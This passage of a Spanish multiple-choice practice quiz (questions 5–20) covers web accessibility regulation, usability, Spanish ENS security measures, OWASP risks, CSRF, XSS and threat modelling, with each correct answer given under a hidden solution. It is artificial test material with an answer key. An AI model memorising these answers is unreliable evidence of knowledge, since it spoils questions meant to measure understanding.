**5.** Según el RD 1112/2018, ¿con qué periodicidad mínima debe revisarse y actualizarse la declaración de accesibilidad?
- a) Cada mes
- b) Cada año
- c) Cada tres años
- d) Solo al crear el sitio web

<details><summary>Solución</summary>

**Correcta: b)** La declaración de accesibilidad debe revisarse y actualizarse al menos una vez al año.

</details>

**6.** ¿Qué norma técnica europea armonizada otorga presunción de conformidad con los requisitos de accesibilidad del RD 1112/2018?
- a) ISO 27001
- b) UNE-EN 301 549
- c) ISO 9001
- d) UNE 139803:2004

<details><summary>Solución</summary>

**Correcta: b)** La UNE-EN 301 549 recoge los requisitos de accesibilidad de productos y servicios TIC y, para la web, incorpora WCAG 2.1 AA.

</details>

**7.** ¿Qué organismo realiza el seguimiento de la accesibilidad de los portales de la Administración en España?
- a) La Agencia Española de Protección de Datos
- b) El Observatorio de Accesibilidad Web (OAW) de la SGAD
- c) El CCN-CERT
- d) El INCIBE

<details><summary>Solución</summary>

**Correcta: b)** El OAW realiza las revisiones de accesibilidad y publica informes y herramientas.

</details>

**8.** Según la norma ISO 9241-11, la usabilidad se mide en términos de:
- a) Rendimiento, seguridad y coste
- b) Eficacia, eficiencia y satisfacción en un contexto de uso
- c) Perceptibilidad, operabilidad y robustez
- d) Confidencialidad, integridad y disponibilidad

<details><summary>Solución</summary>

**Correcta: b)** La ISO 9241-11 define la usabilidad mediante la eficacia, la eficiencia y la satisfacción.

</details>

**9.** Mostrar un mensaje «Paso 2 de 4» en un formulario largo aplica la heurística de Nielsen de:
- a) Prevención de errores
- b) Visibilidad del estado del sistema
- c) Diseño estético y minimalista
- d) Ayuda y documentación

<details><summary>Solución</summary>

**Correcta: b)** El sistema debe mantener al usuario informado de lo que está ocurriendo.

</details>

**10.** ¿Qué método de evaluación de la usabilidad la realizan expertos revisando la interfaz frente a un conjunto de principios, sin usuarios?
- a) Test con usuarios
- b) Evaluación heurística
- c) Card sorting
- d) Test A/B

<details><summary>Solución</summary>

**Correcta: b)** En la evaluación heurística varios expertos inspeccionan la interfaz frente a principios como las heurísticas de Nielsen.

</details>

**11.** ¿Qué medida del ENS se refiere al bloqueo del puesto de trabajo tras un tiempo de inactividad?
- a) mp.eq.1
- b) mp.eq.2
- c) mp.si.5
- d) op.exp.1

<details><summary>Solución</summary>

**Correcta: b)** mp.eq.2 es el bloqueo del puesto de trabajo. mp.eq.1 es el puesto despejado y mp.si.5 el borrado y la destrucción de soportes.

</details>

**12.** ¿Qué medida protege mejor la confidencialidad de los datos de un portátil corporativo en caso de robo?
- a) Instalar un SAI
- b) Cifrar el disco completo (por ejemplo, con BitLocker)
- c) Desfragmentar el disco
- d) Aumentar la memoria RAM

<details><summary>Solución</summary>

**Correcta: b)** Con el disco cifrado, quien robe el equipo no puede leer los datos sin la clave.

</details>

**13.** ¿Qué riesgo ocupa el primer puesto (A01) del OWASP Top 10:2021?
- a) Inyección
- b) Pérdida de control de acceso (Broken Access Control)
- c) Fallos criptográficos
- d) SSRF

<details><summary>Solución</summary>

**Correcta: b)** La pérdida de control de acceso es el primer riesgo en la edición 2021 (y también en la de 2025).

</details>

**14.** ¿Cuál es la defensa principal frente al Cross-Site Request Forgery (CSRF)?
- a) Consultas parametrizadas
- b) Tokens anti-CSRF únicos y cookies con el atributo SameSite
- c) Cifrado del disco
- d) Aumentar la longitud de las contraseñas

<details><summary>Solución</summary>

**Correcta: b)** El token anti-CSRF impide que una web maliciosa forje peticiones válidas, y SameSite evita que el navegador envíe la cookie en peticiones entre sitios.

</details>

**15.** Un atacante guarda un comentario con código JavaScript que luego se ejecuta en el navegador de todos los usuarios que lo visualizan. ¿Qué ataque es?
- a) Inyección SQL
- b) XSS almacenado
- c) CSRF
- d) SSRF

<details><summary>Solución</summary>

**Correcta: b)** El XSS almacenado (persistente) guarda el script en el servidor, que lo sirve a otros usuarios. Se previene codificando la salida y con CSP.

</details>

**16.** ¿Qué técnica de pruebas de seguridad analiza el código fuente sin ejecutar la aplicación?
- a) DAST
- b) SAST
- c) Pentesting
- d) RASP

<details><summary>Solución</summary>

**Correcta: b)** SAST es análisis estático del código. DAST prueba la aplicación en ejecución desde el exterior.

</details>

**17.** ¿Qué identifica un código como CVE-2021-44228?
- a) Un tipo genérico de debilidad
- b) Una vulnerabilidad concreta de un producto concreto
- c) Una puntuación de gravedad
- d) Una norma ISO

<details><summary>Solución</summary>

**Correcta: b)** Un CVE identifica una vulnerabilidad concreta (en este caso, Log4Shell). CWE clasifica tipos de debilidades y CVSS puntúa la gravedad.

</details>

**18.** En el modelo STRIDE, la amenaza «Repudiation» afecta principalmente a:
- a) La confidencialidad
- b) La disponibilidad
- c) El no repudio (la trazabilidad de las acciones)
- d) La integridad

<details><summary>Solución</summary>

**Correcta: c)** El repudio consiste en negar haber realizado una acción. Se combate con registros de auditoría y firma.

</details>

**19.** ¿Cuál de los siguientes es uno de los criterios nuevos de WCAG 2.2?
- a) Contenido no textual (texto alternativo)
- b) Tamaño mínimo del objetivo táctil de 24 × 24 píxeles CSS
- c) Idioma de la página
- d) Subtítulos grabados

<details><summary>Solución</summary>

**Correcta: b)** El criterio 2.5.8 (Target Size Minimum, nivel AA) es nuevo en WCAG 2.2. Los demás existían desde WCAG 2.0.

</details>

**20.** ¿Qué principio de seguridad establece que la configuración inicial de un sistema debe ser la más segura posible?
- a) Seguridad por oscuridad
- b) Seguridad por defecto
- c) Defensa en profundidad
- d) Separación de funciones

<details><summary>Solución</summary>

**Correcta: b)** Seguridad (y privacidad) por defecto: todo lo no necesario está desactivado o cerrado de inicio.

</details>
